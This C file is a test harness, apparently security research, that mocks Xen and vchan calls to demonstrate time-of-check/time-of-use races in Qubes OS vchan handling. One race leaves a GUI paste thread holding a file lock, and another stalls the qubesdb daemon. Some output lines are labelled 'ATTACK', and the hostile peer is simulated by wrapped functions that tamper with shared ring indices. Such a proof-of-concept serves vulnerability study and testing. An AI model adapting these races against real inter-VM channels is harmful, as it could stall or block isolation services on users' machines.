#define _GNU_SOURCE
#define XC_WANT_COMPAT_EVTCHN_API
#include <assert.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <pthread.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/file.h>
#include <sys/socket.h>
#include <unistd.h>
#include <xenctrl.h>
#include <xenevtchn.h>
#include <xenstore.h>

#include "libvchan.h"
#include "libvchan_private.h"
#include "qubesdb.h"
#include "qubesdb_internal.h"
#include "double-buffer.h"
#include "txrx.h"

struct xs_handle {
    int pipe_r;
    int pipe_w;
    int pending_watches;
};

static int g_vchan_pipe[2] = {-1, -1};
static int g_entered_wait_pipe[2] = {-1, -1};
static struct xs_handle g_death_xs = {-1, -1, 0};

static volatile int g_arm_read_toctou = 0;
static volatile int g_arm_write_toctou = 0;
static volatile int g_notify_on_wait = 0;

int __real_poll(struct pollfd *fds, nfds_t nfds, int timeout);
int __real_libxenvchan_data_ready(struct libxenvchan *ctrl);
int __real_libxenvchan_buffer_space(struct libxenvchan *ctrl);

int __wrap_libxenvchan_data_ready(struct libxenvchan *ctrl) {
    int ready = __real_libxenvchan_data_ready(ctrl);
    if (g_arm_read_toctou == 1 && ready > 0) {
        g_arm_read_toctou = 2;
        ctrl->read.shr->prod = ctrl->read.shr->cons;
    }
    return ready;
}

int __wrap_libxenvchan_buffer_space(struct libxenvchan *ctrl) {
    int space = __real_libxenvchan_buffer_space(ctrl);
    if (g_arm_write_toctou == 1 && space > 0) {
        g_arm_write_toctou = 2;
        uint32_t ring_sz = 1U << ctrl->write.order;
        ctrl->write.shr->prod = ctrl->write.shr->cons + ring_sz;
    }
    return space;
}

int __wrap_poll(struct pollfd *fds, nfds_t nfds, int timeout) {
    if (g_notify_on_wait && timeout == -1 && nfds >= 1 &&
        fds[0].fd == g_vchan_pipe[0]) {
        g_notify_on_wait = 0;
        uint8_t b = 1;
        ssize_t n = write(g_entered_wait_pipe[1], &b, 1);
        assert(n == 1);
    }
    return __real_poll(fds, nfds, timeout);
}

int xenevtchn_fd(xenevtchn_handle *xce) {
    (void)xce;
    return g_vchan_pipe[0];
}

xenevtchn_port_or_error_t xenevtchn_pending(xenevtchn_handle *xce) {
    (void)xce;
    if (g_notify_on_wait) {
        g_notify_on_wait = 0;
        uint8_t sig = 1;
        ssize_t sn = write(g_entered_wait_pipe[1], &sig, 1);
        assert(sn == 1);
    }
    uint8_t b = 0;
    ssize_t n = read(g_vchan_pipe[0], &b, 1);
    assert(n == 1);
    return 42;
}

int xenevtchn_unmask(xenevtchn_handle *xce, evtchn_port_t port) {
    (void)xce;
    (void)port;
    return 0;
}

int xc_domain_getinfo(xc_interface *xch, uint32_t first_domid,
                      unsigned int max_doms, xc_dominfo_t *info) {
    (void)xch;
    (void)max_doms;
    memset(info, 0, sizeof(*info));
    info->domid = first_domid;
    info->dying = 0;
    return 1;
}

int xc_evtchn_status(xc_interface *xch, xc_evtchn_status_t *status) {
    (void)xch;
    status->status = EVTCHNSTAT_interdomain;
    return 0;
}

int xc_interface_close(xc_interface *xch) {
    (void)xch;
    return 0;
}

struct xs_handle *xs_open(unsigned long flags) {
    (void)flags;
    return &g_death_xs;
}

void xs_close(struct xs_handle *xsh) {
    (void)xsh;
}

bool xs_watch(struct xs_handle *h, const char *path, const char *token) {
    (void)h;
    (void)path;
    (void)token;
    return true;
}

int xs_fileno(struct xs_handle *h) {
    return h->pipe_r;
}

char **xs_check_watch(struct xs_handle *h) {
    (void)h;
    errno = EAGAIN;
    return NULL;
}

bool xs_rm(struct xs_handle *h, xs_transaction_t t, const char *path) {
    (void)h;
    (void)t;
    (void)path;
    return true;
}

char **xs_directory(struct xs_handle *h, xs_transaction_t t, const char *path,
                    unsigned int *num) {
    (void)h;
    (void)t;
    (void)path;
    *num = 1;
    return calloc(1, sizeof(char *));
}

xs_transaction_t xs_transaction_start(struct xs_handle *h) {
    (void)h;
    return 1;
}

bool xs_transaction_end(struct xs_handle *h, xs_transaction_t t, bool abort_tx) {
    (void)h;
    (void)t;
    (void)abort_tx;
    return true;
}

struct test_vchan_ctx {
    struct vchan_interface ring;
    uint8_t read_buf[4096];
    uint8_t write_buf[4096];
    struct libxenvchan xv;
    libvchan_t ctrl;
};

static void init_vchan_ctx(struct test_vchan_ctx *ctx, int is_server) {
    memset(ctx, 0, sizeof(*ctx));
    ctx->ring.cli_live = 1;
    ctx->ring.srv_live = 1;
    ctx->xv.ring = &ctx->ring;
    ctx->xv.event = (xenevtchn_handle *)0x1;
    ctx->xv.event_port = 42;
    ctx->xv.is_server = is_server ? 1 : 0;
    ctx->xv.blocking = 1;
    ctx->xv.read.shr = &ctx->ring.left;
    ctx->xv.read.buffer = ctx->read_buf;
    ctx->xv.read.order = 12;
    ctx->xv.write.shr = &ctx->ring.right;
    ctx->xv.write.buffer = ctx->write_buf;
    ctx->xv.write.order = 12;

    ctx->ctrl.xenvchan = &ctx->xv;
    ctx->ctrl.remote_domain = 12;
    ctx->ctrl.xc_handle = (xc_interface *)0x1;
#if R44_BUILD
    libvchan__watch_peer_death(&ctx->ctrl);
#endif
}

static void cleanup_vchan_ctx(struct test_vchan_ctx *ctx) {
#if R44_BUILD
    if (ctx->ctrl.death_xs) {
        close(ctx->ctrl.epoll_fd);
    }
#else
    (void)ctx;
#endif
}

struct gui_paste_args {
    libvchan_t *vchan;
    int lock_fd;
    char payload[64];
};

static void *gui_paste_thread(void *arg) {
    struct gui_paste_args *a = (struct gui_paste_args *)arg;
    assert(flock(a->lock_fd, LOCK_EX) == 0);
    write_data(a->vchan, a->payload, (int)sizeof(a->payload));
    assert(flock(a->lock_fd, LOCK_UN) == 0);
    return NULL;
}

static void test_gui_txrx_appviewer_lock_toctou(const char *lock_path) {
    double_buffer_init();
    struct test_vchan_ctx ctx;
    init_vchan_ctx(&ctx, 0);

    int lock_fd_1 = open(lock_path, O_CREAT | O_RDWR, 0600);
    int lock_fd_2 = open(lock_path, O_RDWR);
    assert(lock_fd_1 >= 0 && lock_fd_2 >= 0);

    struct gui_paste_args args;
    args.vchan = &ctx.ctrl;
    args.lock_fd = lock_fd_1;
    memset(args.payload, 'A', sizeof(args.payload));

    assert(flock(lock_fd_1, LOCK_EX) == 0);
    write_data(&ctx.ctrl, args.payload, (int)sizeof(args.payload));
    assert(flock(lock_fd_1, LOCK_UN) == 0);
    int ctrl_peer_lock = flock(lock_fd_2, LOCK_EX | LOCK_NB);
    assert(ctrl_peer_lock == 0);
    assert(flock(lock_fd_2, LOCK_UN) == 0);
    printf("[Q44-G-0005-01 CONTROL] paste_completed peer_guid_flock_rc=%d\n",
           ctrl_peer_lock);

    ctx.xv.write.shr->cons = 0;
    ctx.xv.write.shr->prod = 0;
    g_notify_on_wait = 1;
    g_arm_write_toctou = 1;

    pthread_t tid;
    assert(pthread_create(&tid, NULL, gui_paste_thread, &args) == 0);

    uint8_t entered = 0;
    assert(read(g_entered_wait_pipe[0], &entered, 1) == 1);

    errno = 0;
    int atk_peer_lock = flock(lock_fd_2, LOCK_EX | LOCK_NB);
    int atk_errno = errno;
    printf("[Q44-G-0005-01 ATTACK write_data TOCTOU] thread_parked_in_vchan_wait=1 "
           "peer_guid_flock_rc=%d errno=%d(EWOULDBLOCK=%d)\n",
           atk_peer_lock, atk_errno, atk_errno == EWOULDBLOCK);
    assert(atk_peer_lock == -1 && atk_errno == EWOULDBLOCK);

    ctx.xv.write.shr->cons = ctx.xv.write.shr->prod;
    uint8_t wake = 1;
    assert(write(g_vchan_pipe[1], &wake, 1) == 1);
    assert(pthread_join(tid, NULL) == 0);

    int after_peer_lock = flock(lock_fd_2, LOCK_EX | LOCK_NB);
    assert(after_peer_lock == 0);
    assert(flock(lock_fd_2, LOCK_UN) == 0);

    close(lock_fd_1);
    close(lock_fd_2);
    cleanup_vchan_ctx(&ctx);
}

static int dummy_watch_notify(struct client *c, char *buf, size_t len) {
    (void)c;
    (void)buf;
    (void)len;
    return 1;
}

static void *qdb_read_thread(void *arg) {
    struct db_daemon_data *d = (struct db_daemon_data *)arg;
    int rc = handle_vchan_data(d);
    return (void *)(intptr_t)rc;
}

static void *qdb_write_thread(void *arg) {
    struct db_daemon_data *d = (struct db_daemon_data *)arg;
    struct qdb_hdr hdr;
    memset(&hdr, 0, sizeof(hdr));
    hdr.type = QDB_CMD_WRITE;
    strncpy(hdr.path, "/k", sizeof(hdr.path) - 1);
    int rc = write_vchan_or_client(d, NULL, (char *)&hdr, (int)sizeof(hdr));
    return (void *)(intptr_t)rc;
}

static void test_qubesdb_toctou(void) {
    struct test_vchan_ctx ctx;
    init_vchan_ctx(&ctx, 1);

    struct db_daemon_data d;
    memset(&d, 0, sizeof(d));
    d.vchan = &ctx.ctrl;
    d.remote_connected = 1;
    d.vchan_pending_hdr.type = QDB_INVALID_CMD;
    d.db = qubesdb_init(dummy_watch_notify);
    d.vchan_buffer = buffer_create();

    struct qdb_hdr whdr;
    memset(&whdr, 0, sizeof(whdr));
    whdr.type = QDB_CMD_WRITE;
    strncpy(whdr.path, "/test-key", sizeof(whdr.path) - 1);
    whdr.data_len = 4;
    memcpy(ctx.read_buf, &whdr, sizeof(whdr));
    memcpy(ctx.read_buf + sizeof(whdr), "val\0", 4);
    ctx.xv.read.shr->cons = 0;
    ctx.xv.read.shr->prod = sizeof(whdr);

    int sp[2];
    assert(socketpair(AF_UNIX, SOCK_STREAM, 0, sp) == 0);

    g_notify_on_wait = 1;
    g_arm_read_toctou = 1;

    pthread_t tid_r;
    assert(pthread_create(&tid_r, NULL, qdb_read_thread, &d) == 0);
    uint8_t entered = 0;
    assert(read(g_entered_wait_pipe[0], &entered, 1) == 1);

    struct qdb_hdr qreq;
    memset(&qreq, 0, sizeof(qreq));
    qreq.type = QDB_CMD_READ;
    strncpy(qreq.path, "/qubes-ip", sizeof(qreq.path) - 1);
    assert(write(sp[0], &qreq, sizeof(qreq)) == (ssize_t)sizeof(qreq));
    struct pollfd pfd = {.fd = sp[0], .events = POLLIN, .revents = 0};
    int qpoll = __real_poll(&pfd, 1, 0);
    printf("[Q44-G-0055-01 ATTACK handle_vchan_data TOCTOU] "
           "daemon_parked_in_libvchan_recv=1 dom0_qubesd_reply_ready=%d\n",
           qpoll);
    assert(qpoll == 0);

    ctx.xv.read.shr->prod = sizeof(whdr) + 4;
    uint8_t wake = 1;
    assert(write(g_vchan_pipe[1], &wake, 1) == 1);
    void *r_ret = NULL;
    assert(pthread_join(tid_r, &r_ret) == 0);
    assert((intptr_t)r_ret == 1);

    ctx.xv.write.shr->cons = 0;
    ctx.xv.write.shr->prod = 0;
    g_notify_on_wait = 1;
    g_arm_write_toctou = 1;

    pthread_t tid_w;
    assert(pthread_create(&tid_w, NULL, qdb_write_thread, &d) == 0);
    assert(read(g_entered_wait_pipe[0], &entered, 1) == 1);
    printf("[Q44-G-0055-01 ATTACK vchan_write_nonblock TOCTOU] "
           "daemon_parked_in_libvchan_write=1\n");

    ctx.xv.write.shr->cons = ctx.xv.write.shr->prod;
    assert(write(g_vchan_pipe[1], &wake, 1) == 1);
    void *w_ret = NULL;
    assert(pthread_join(tid_w, &w_ret) == 0);
    assert((intptr_t)w_ret == 1);

    close(sp[0]);
    close(sp[1]);
    buffer_free(d.vchan_buffer);
    qubesdb_destroy(d.db);
    cleanup_vchan_ctx(&ctx);
}

int main(int argc, char **argv) {
    assert(argc == 2);
    assert(pipe(g_vchan_pipe) == 0);
    assert(pipe(g_entered_wait_pipe) == 0);
    int xs_p[2];
    assert(pipe(xs_p) == 0);
    g_death_xs.pipe_r = xs_p[0];
    g_death_xs.pipe_w = xs_p[1];

    printf("=== LEAD 5 TOCTOU HARNESS R44_BUILD=%d ===\n", R44_BUILD);
    test_gui_txrx_appviewer_lock_toctou(argv[1]);
    test_qubesdb_toctou();

    close(g_vchan_pipe[0]);
    close(g_vchan_pipe[1]);
    close(g_entered_wait_pipe[0]);
    close(g_entered_wait_pipe[1]);
    close(xs_p[0]);
    close(xs_p[1]);
    return 0;
}
